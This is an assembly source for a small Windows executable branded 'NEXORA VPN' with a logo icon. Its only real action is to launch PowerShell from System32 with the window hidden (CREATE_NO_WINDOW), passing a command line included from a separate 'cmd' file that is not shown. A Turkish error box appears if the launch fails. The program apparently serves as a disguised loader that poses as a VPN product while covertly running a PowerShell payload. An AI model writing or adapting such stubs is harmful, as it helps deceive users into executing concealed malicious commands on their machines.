.intel_syntax noprefix
.text
.global start
start:
 sub rsp, 248
 lea rcx,[rip+path]
 mov edx,260
 call [rip+sys]
 test eax,eax
 jz fail
 cmp eax,200
 ja fail
 lea rdi,[rip+path]
 lea rdi,[rdi+rax*2]
 lea rsi,[rip+suffix]
 mov ecx,(endpath-suffix)
 rep movsb
 xor eax,eax
 mov rdi,rsp
 mov ecx,30
 rep stosq
 mov DWORD PTR [rsp+80],104
 lea rax,[rsp+80]
 mov [rsp+64],rax
 lea rax,[rsp+192]
 mov [rsp+72],rax
 mov DWORD PTR [rsp+40],0x08000000
 lea rcx,[rip+path]
 lea rdx,[rip+cmd]
 xor r8d,r8d
 xor r9d,r9d
 call [rip+create]
 test eax,eax
 jz fail
 xor ecx,ecx
 call [rip+quit]
fail:
 xor ecx,ecx
 lea rdx,[rip+msg]
 lea r8,[rip+title]
 mov r9d,16
 call [rip+box]
 mov ecx,1
 call [rip+quit]
.data
path: .zero 520
suffix: .incbin "suffix"
endpath:
cmd: .incbin "cmd"
msg: .asciz "Windows PowerShell baslatilamadi."
title: .asciz "NEXORA VPN"
.section .idata$2,"aw"
.long ilt-0x400000,0,0,kernel-0x400000,iat-0x400000
.long ilt2-0x400000,0,0,user-0x400000,box-0x400000
.zero 20
.balign 8
ilt:
.long n1-0x400000,0,n2-0x400000,0,n3-0x400000,0,0,0
ilt2:
.long n4-0x400000,0,0,0
iat:
sys: .long n1-0x400000,0
create: .long n2-0x400000,0
quit: .long n3-0x400000,0,0,0
box: .long n4-0x400000,0,0,0
kernel: .asciz "KERNEL32.dll"
user: .asciz "USER32.dll"
.balign 2
n1: .short 0
.asciz "GetSystemDirectoryW"
.balign 2
n2: .short 0
.asciz "CreateProcessW"
.balign 2
n3: .short 0
.asciz "ExitProcess"
.balign 2
n4: .short 0
.asciz "MessageBoxA"
.section .rsrc,"a"
root:
.zero 14
.short 2
.long 3,0x80000020,14,0x80000038
.zero 14
.short 1
.long 1,0x80000050
.zero 14
.short 1
.long 1,0x80000068
.zero 14
.short 1
.long 0,128
.zero 14
.short 1
.long 0,144
.long pixels-0x400000,finish-pixels,0,0
.long groupicon-0x400000,20,0,0
groupicon:
.incbin "logo.ico",0,18
.short 1
pixels:
.incbin "logo.ico",22
finish:
